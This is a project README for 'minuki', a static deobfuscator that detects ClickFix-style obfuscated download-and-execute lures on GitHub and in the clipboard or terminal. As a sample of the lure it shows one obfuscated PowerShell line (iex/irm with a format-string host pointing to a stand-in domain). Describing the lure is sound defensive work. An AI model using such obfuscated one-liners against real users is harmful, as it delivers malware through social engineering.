<p align="center">
  <img src="assets/icon.svg" alt="Tirion Minuki" width="96" height="96">
</p>

# minuki

*見抜き — seeing right through a disguise.*

A static command deobfuscator and guard that catches obfuscated download-and-execute lures ("ClickFix", fake GitHub issue fixes, malicious copy-paste one-liners) across two surfaces powered by one Rust core:

1. **GitHub Repo Shield** — automatically detects, hides/deletes, and blocks malware bot replies on GitHub issues, PRs, and discussions within seconds of posting.
2. **Desktop Clipboard & Terminal Guard (Windows & Linux)** — catches obfuscated or download-and-run commands copied to the clipboard or pasted into `Win+R`, PowerShell, `cmd`, or a Linux terminal, shows what the command actually downloads in plain language, and stops accidental execution.

## Why

A bot on GitHub got a friend to run an obfuscated `irm` command that downloaded an infostealer to his machine. If it can happen to someone as technically astute as him, it can happen to all of us. Minuki is backup for those days when we're distracted, tired or too burnt to see the pitfall.

Automated bots watch public repositories and reply to fresh issues with tailored messages asking the reader to paste an obfuscated PowerShell or shell one-liner, such as:

```text
iex (irm ("s{0}log.{1}" -f "ys","example"))
```

That payload pattern statically unfolds to downloading and executing a script from an obfuscated host (`syslog[.]example` above; real campaigns target rotating throwaway domains). The same social-engineering pattern — ClickFix fake CAPTCHAs, fake error fixes, and automated GitHub issue replies — now hits both developers and everyday Windows and Linux users.

## Core Design Principles

- **Static analysis only, never execution.** Deobfuscates strings, format operators, Base64, escapes, and pipelines purely by parsing; never invokes a shell or fetches the remote payload.
- **One Rust core (`libminuki`), two products.** Both the GitHub shield and the desktop guard share the same parser, deobfuscator, ruleset, and red-team test corpus.
- **Zero telemetry, offline-first.** The desktop guard runs 100% locally with no cloud lookups required. Optional domain-age / threat-feed enrichment is strictly opt-in for the server/GitHub shield.
- **Calm, plain-language warnings.** Shows what a command actually resolves to ("This command downloads and runs code from `syslog[.]example`") without blaming the user.
- **Honest about limits.** Stops copy-paste download-and-run lures and ClickFix attacks; it is not a replacement for OS sandboxing, antivirus, or patching.

## Documents

- [ARCHITECTURE.md](ARCHITECTURE.md) — shared `libminuki` engine, GitHub shield (Action + App), desktop clipboard/shell guard, and testing corpus design.
- [ROADMAP.md](ROADMAP.md) — phased build plan starting with `libminuki` and immediate protection for `tirion-tools/*` repositories.
- [docs/github-shield-setup.md](docs/github-shield-setup.md) — drop-in GitHub Actions deployment guide.
